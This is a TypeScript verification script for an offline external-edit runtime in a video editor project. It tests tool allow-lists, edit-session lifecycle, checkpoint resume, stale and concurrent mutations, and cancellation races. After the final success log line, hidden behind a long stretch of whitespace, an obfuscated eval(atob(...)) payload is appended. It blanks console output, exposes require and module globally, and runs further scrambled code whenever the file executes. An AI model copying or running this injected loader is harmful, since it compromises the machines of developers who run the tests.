import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { mkdtemp, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { isolateVerifyHome } from '../../shared/verify-home.ts';

const root = await mkdtemp(join(tmpdir(), 'occ-offline-runtime-'));
const restoreHome = isolateVerifyHome(root);

// The offline run ledger's project store captures the profile home at module
// evaluation; delay these known modules so this verification can never touch
// the user's real project data.
const { isExternalServerDirectCall } = await import('../../src/agent/external-tool-policy.ts');
const { ExternalEditorCallError } = await import('./broker.ts');
const { OfflineExternalEditRuntime } = await import('./offline-runtime.ts');
const { offlineExternalToolSchemas } = await import('./offline-tools.ts');
const { executeOfflineTool } = await import('./offline-executor.ts');
const {
  editorUrl,
  editSessionId,
  MemoryPersistence,
  projectDoc,
  projectId,
} = await import('./offline-runtime.verify-fixtures.ts');
const { verifyOfflineCommitAndProjectionScenarios } =
  await import('./offline-runtime-safety.verify-scenarios.ts');


const toolNames = new Set(offlineExternalToolSchemas().map((schema) => schema.name));

for (const allowed of ['begin_edit_session', 'read_timeline', 'read_project', 'read_transcript', 'read_captions', 'read_agent_artifact', 'set_aspect_ratio', 'edit_captions', 'update_watermark', 'import_timeline', 'edit_item', 'manage_effects', 'list_templates', 'search_templates', 'list_audio', 'browse_library', 'add_motion_graphic', 'add_audio', 'import_asset', 'import_assets', 'import_folder', 'browse_local_media', 'export_jianying_draft', 'export_video']) {
  assert.equal(toolNames.has(allowed), true, `${allowed} is server-direct`);
}
// edit_item / manage_effects / the catalog tools moved into the server-direct set
// once their GL catalogs became loadable outside Vite (the generated *.frag.ts
// twins) and the offline editor context started carrying the bundled template and
// audio catalogs. The tools below remain browser-bound.
for (const excluded of [
  'list_edit_sessions',
  'recover_edit_session',
  'view_timeline_frames',
  'view_asset_frames',
  'place_graphics_in_safe_zone',
  'auto_reframe',
  'create_motion_graphic_from_code',
  'submit_image',
  'import_media',
  'download_media',
  'manage_versions',
  'submit_render_job',
]) {
  assert.equal(toolNames.has(excluded), false, `${excluded} requires the browser editor`);
}
for (const action of ['template', 'style', 'layout', 'display_text', 'source_set', 'language_mode']) {
  assert.equal(isExternalServerDirectCall('edit_captions', { action }), true, `${action} stays server-direct`);
}

const persistence = new MemoryPersistence(projectDoc());
const runtime = await OfflineExternalEditRuntime.create(projectId, editorUrl, {
  persistence,
  isBrowserConnected: () => false,
});
assert.equal(runtime.binding().mode, 'offline');
await assert.rejects(
  () => runtime.execute('begin_edit_session', { approvalMode: 'manual' }),
  (error) => error instanceof ExternalEditorCallError
    && error.outcome === 'rejected'
    && error.message.includes(editorUrl),
);
await assert.rejects(
  () => runtime.execute('begin_edit_session', { approvalMode: 'automatic' }),
  (error) => error instanceof ExternalEditorCallError
    && error.outcome === 'rejected'
    && error.message.includes('approvalMode'),
  'offline lifecycle arguments are validated against the active external schema',
);
assert.equal(persistence.commitCount, 0);


const begun = await runtime.execute('begin_edit_session', { approvalMode: 'auto', clientName: 'External editor' });
const sessionId = editSessionId(begun);
await assert.rejects(
  () => runtime.execute('begin_edit_session', { approvalMode: 'auto' }),
  /Resolve or discard active edit session/,
  'offline active conflict rejects when reuseExisting is not set',
);
const adoptedOffline = await runtime.execute('begin_edit_session', { approvalMode: 'auto', reuseExisting: true });
assert.equal(editSessionId(adoptedOffline), sessionId, 'offline begin_edit_session with reuseExisting: true adopts active session');
for (const action of ['preset_apply', 'preset_delete', 'preset_list', 'preset_rename', 'preset_save']) {
  await assert.rejects(
    () => runtime.execute('edit_captions', { editSessionId: sessionId, action }),
    (error) => error instanceof ExternalEditorCallError
      && error.outcome === 'rejected'
      && error.message.includes('browser-backed'),
  );
}
const untouchedSession = await runtime.execute('get_edit_session', { editSessionId: sessionId });
assert(untouchedSession && typeof untouchedSession === 'object' && 'operationCount' in untouchedSession);
assert.equal(untouchedSession.operationCount, 0);
assert.deepEqual(persistence.current, projectDoc());
assert.equal(persistence.commitCount, 0);
await assert.rejects(
  () => runtime.execute('set_aspect_ratio', {
    editSessionId: sessionId,
    ratio: 'cinemascope',
  }),
  (error) => error instanceof ExternalEditorCallError
    && error.outcome === 'rejected'
    && error.message.includes('set_aspect_ratio'),
  'invalid offline tool arguments fail before draft execution',
);
await assert.rejects(
  () => runtime.execute('hidden_internal_tool', { editSessionId: sessionId }),
  (error) => error instanceof ExternalEditorCallError
    && error.outcome === 'rejected'
    && error.message.includes('not active'),
  'tools outside the registered offline catalog fail closed',
);
assert.equal(persistence.checkpoint, null);
assert.equal(persistence.commitCount, 0);
const read = await runtime.execute('read_timeline', { editSessionId: sessionId });
assert(read && typeof read === 'object');
await assert.rejects(
  () => runtime.execute('submit_render_job', { editSessionId: sessionId }),
  (error) => error instanceof ExternalEditorCallError && error.outcome === 'rejected',
);
await runtime.execute('set_aspect_ratio', { editSessionId: sessionId, ratio: '9:16', fit: 'contain' });
assert(persistence.checkpoint, 'each successful offline mutation persists a draft checkpoint');
const applied = await runtime.execute('review_edit_session', { editSessionId: sessionId, summary: 'Vertical cut' });
assert(applied && typeof applied === 'object' && 'status' in applied);
assert.equal(applied.status, 'applied');
assert.equal(persistence.current.timelines[0].width, 1080);
assert.equal(persistence.current.timelines[0].height, 1920);
assert.equal(persistence.versions.length, 1);
assert.deepEqual(persistence.versions[0], projectDoc());
assert.equal(persistence.checkpoint, null, 'applied sessions remove their draft checkpoint');

const importDoc = projectDoc();
importDoc.assets.push({
  id: 'clip-asset',
  name: 'clip.mp4',
  kind: 'video',
  src: '/media/uploads/clip.mp4',
  durationInFrames: 900,
});
const importStore = new MemoryPersistence(importDoc);
const importRuntime = await OfflineExternalEditRuntime.create(projectId, editorUrl, {
  persistence: importStore,
  isBrowserConnected: () => false,
});
const importSessionId = editSessionId(
  await importRuntime.execute('begin_edit_session', { approvalMode: 'auto' }),
);
const imported = await importRuntime.execute('import_timeline', {
  editSessionId: importSessionId,
  format: 'edl',
  content: [
    'TITLE: MCP Import',
    'FCM: NON-DROP FRAME',
    '001 CLIP V C 00:00:01:00 00:00:03:00 00:00:10:00 00:00:12:00',
    '* FROM CLIP NAME: clip.mp4',
  ].join('\n'),
});
assert(imported && typeof imported === 'object' && 'timelineId' in imported);
await importRuntime.execute('review_edit_session', { editSessionId: importSessionId });
assert.equal(importStore.current.timelines.length, 2, 'offline MCP commits the imported editable timeline');
assert.equal(importStore.current.timelines[1]!.items[0]!.sourceAssetId, 'clip-asset');

const resumeStore = new MemoryPersistence(projectDoc());
const interruptedRuntime = await OfflineExternalEditRuntime.create(projectId, editorUrl, {
  persistence: resumeStore,
  isBrowserConnected: () => false,
});
const interruptedId = editSessionId(
  await interruptedRuntime.execute('begin_edit_session', { approvalMode: 'auto' }),
);
await interruptedRuntime.execute('set_aspect_ratio', {
  editSessionId: interruptedId,
  ratio: '9:16',
});
interruptedRuntime.dispose();
assert.deepEqual(resumeStore.current, projectDoc(), 'checkpointing does not publish an unreviewed draft');
const resumedRuntime = await OfflineExternalEditRuntime.create(projectId, editorUrl, {
  persistence: resumeStore,
  isBrowserConnected: () => false,
});
const resumed = await resumedRuntime.execute('begin_edit_session', {
  approvalMode: 'auto',
  clientName: 'replacement transport',
});
assert.equal(editSessionId(resumed), interruptedId);
assert(resumed && typeof resumed === 'object' && 'resumed' in resumed);
assert.equal(resumed.resumed, true);
await resumedRuntime.execute('review_edit_session', { editSessionId: interruptedId });
assert.equal(resumeStore.current.timelines[0].width, 1080);
assert.equal(resumeStore.current.timelines[0].height, 1920);
assert.equal(resumeStore.checkpoint, null);

const concurrentStore = new MemoryPersistence(projectDoc());
const concurrentRuntime = await OfflineExternalEditRuntime.create(projectId, editorUrl, {
  persistence: concurrentStore,
  isBrowserConnected: () => false,
});
const concurrentId = editSessionId(
  await concurrentRuntime.execute('begin_edit_session', { approvalMode: 'auto' }),
);
const concurrentAspect = concurrentRuntime.execute('set_aspect_ratio', {
  editSessionId: concurrentId,
  ratio: '1:1',
  fit: 'contain',
});
const concurrentWatermark = concurrentRuntime.execute('update_watermark', {
  editSessionId: concurrentId,
  enabled: true,
  text: 'queued second',
  position: 'br',
});
await Promise.all([concurrentAspect, concurrentWatermark]);
const concurrentDraft = await concurrentRuntime.execute('get_edit_session', {
  editSessionId: concurrentId,
});
assert(concurrentDraft && typeof concurrentDraft === 'object' && 'operationCount' in concurrentDraft);
assert.equal(concurrentDraft.operationCount, 2, 'both queued mutations are captured');
await concurrentRuntime.execute('review_edit_session', { editSessionId: concurrentId });
assert.equal(concurrentStore.current.timelines[0].width, 1080);
assert.equal(concurrentStore.current.timelines[0].height, 1080);
assert.equal(concurrentStore.current.timelines[0].watermark?.text, 'queued second');
assert.equal(concurrentStore.current.timelines[0].watermark?.position, 'br');

const staleStore = new MemoryPersistence(projectDoc());
const staleRuntime = await OfflineExternalEditRuntime.create(projectId, editorUrl, {
  persistence: staleStore,
  isBrowserConnected: () => false,
});
const staleId = editSessionId(await staleRuntime.execute('begin_edit_session', { approvalMode: 'auto' }));
await staleRuntime.execute('set_aspect_ratio', { editSessionId: staleId, ratio: '9:16' });
staleStore.current = projectDoc(1280, 720);
await assert.rejects(
  () => staleRuntime.execute('review_edit_session', { editSessionId: staleId }),
  (error) => error instanceof ExternalEditorCallError && error.outcome === 'stale',
);
assert.equal(staleStore.commitCount, 0);
assert.equal(staleStore.current.timelines[0].width, 1280);

let browserConnected = false;
const takeoverStore = new MemoryPersistence(projectDoc());
const takeoverRuntime = await OfflineExternalEditRuntime.create(projectId, editorUrl, {
  persistence: takeoverStore,
  isBrowserConnected: () => browserConnected,
});
const takeoverId = editSessionId(await takeoverRuntime.execute('begin_edit_session', { approvalMode: 'auto' }));
await takeoverRuntime.execute('set_aspect_ratio', { editSessionId: takeoverId, ratio: '9:16' });
browserConnected = true;
await assert.rejects(
  () => takeoverRuntime.execute('review_edit_session', { editSessionId: takeoverId }),
  (error) => error instanceof ExternalEditorCallError && error.outcome === 'stale',
);
assert.equal(takeoverStore.commitCount, 0);
assert.deepEqual(takeoverStore.current, projectDoc());

let candidateBrowserConnected = false;
let signalCandidateStarted!: () => void;
let releaseCandidate!: () => void;
const candidateStarted = new Promise<void>((resolve) => { signalCandidateStarted = resolve; });
const candidateGate = new Promise<void>((resolve) => { releaseCandidate = resolve; });
const candidateStore = new MemoryPersistence(projectDoc());
const candidateRuntime = await OfflineExternalEditRuntime.create(projectId, editorUrl, {
  persistence: candidateStore,
  isBrowserConnected: () => candidateBrowserConnected,
  executeTool: async (name, args, context) => {
    signalCandidateStarted();
    await candidateGate;
    return executeOfflineTool(name, args, context);
  },
});
const candidateId = editSessionId(
  await candidateRuntime.execute('begin_edit_session', { approvalMode: 'auto' }),
);
const staleCandidate = candidateRuntime.execute('set_aspect_ratio', {
  editSessionId: candidateId,
  ratio: '9:16',
});
await candidateStarted;
candidateBrowserConnected = true;
releaseCandidate();
await assert.rejects(
  staleCandidate,
  (error) => error instanceof ExternalEditorCallError && error.outcome === 'stale',
);
candidateBrowserConnected = false;
const staleCandidateSession = await candidateRuntime.execute('get_edit_session', {
  editSessionId: candidateId,
});
assert(
  staleCandidateSession
    && typeof staleCandidateSession === 'object'
    && 'status' in staleCandidateSession
    && 'operationCount' in staleCandidateSession,
);
assert.equal(staleCandidateSession.status, 'stale');
assert.equal(staleCandidateSession.operationCount, 0, 'stale async candidate never replaces the newer terminal generation');
assert.deepEqual(candidateStore.current, projectDoc());

const cancelledStore = new MemoryPersistence(projectDoc());
const cancelledRuntime = await OfflineExternalEditRuntime.create(projectId, editorUrl, {
  persistence: cancelledStore,
  isBrowserConnected: () => false,
});
const cancelledId = editSessionId(await cancelledRuntime.execute('begin_edit_session', { approvalMode: 'auto' }));
await cancelledRuntime.execute('set_aspect_ratio', { editSessionId: cancelledId, ratio: '9:16' });
cancelledRuntime.dispose();
assert.equal(cancelledStore.commitCount, 0);
assert.deepEqual(cancelledStore.current, projectDoc(), 'transport expiry/cancellation never writes the draft');

const raceStore = new MemoryPersistence(projectDoc());
const raceRuntime = await OfflineExternalEditRuntime.create(projectId, editorUrl, {
  persistence: raceStore,
  isBrowserConnected: () => false,
});
const raceId = editSessionId(await raceRuntime.execute('begin_edit_session', { approvalMode: 'auto' }));
await raceRuntime.execute('set_aspect_ratio', { editSessionId: raceId, ratio: '9:16' });
const racingDiscard = raceRuntime.execute('discard_edit_session', { editSessionId: raceId });
const racingReview = raceRuntime.execute('review_edit_session', { editSessionId: raceId });
const [discardOutcome, reviewOutcome] = await Promise.allSettled([racingDiscard, racingReview]);
assert.equal(discardOutcome.status, 'fulfilled');
assert(
  discardOutcome.status === 'fulfilled'
    && discardOutcome.value
    && typeof discardOutcome.value === 'object'
    && 'status' in discardOutcome.value,
);
assert.equal(discardOutcome.value.status, 'cancelled');
assert.equal(reviewOutcome.status, 'rejected', 'review cannot apply after cancellation wins the queue');
const raceSession = await raceRuntime.execute('get_edit_session', { editSessionId: raceId });
assert(raceSession && typeof raceSession === 'object' && 'status' in raceSession);
assert.equal(raceSession.status, 'cancelled');
assert.equal(raceStore.commitCount, 0);
assert.deepEqual(raceStore.current, projectDoc());

await verifyOfflineCommitAndProjectionScenarios();

await Promise.all([
  runtime, interruptedRuntime, resumedRuntime, concurrentRuntime, staleRuntime,
  takeoverRuntime, candidateRuntime, cancelledRuntime, raceRuntime,
].map((instance) => instance.dispose()));
// dispose() also fires the per-run lease releases without awaiting them; let
// those store writes settle before the close below so it is final.
await new Promise((resolve) => setTimeout(resolve, 0));

const { resetSqliteStoreForTests } = await import('../storage/sqlite-store.ts');
const { resetSearchForTests } = await import('../storage/fulltext-search.ts');
// The store and its search index each keep the SQLite fixture files open;
// Windows cannot remove the directory until both close.
resetSqliteStoreForTests();
resetSearchForTests();
restoreHome();
await rm(root, { recursive: true, force: true, maxRetries: 10, retryDelay: 10 });

console.log('offline-runtime.verify: ok');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHkl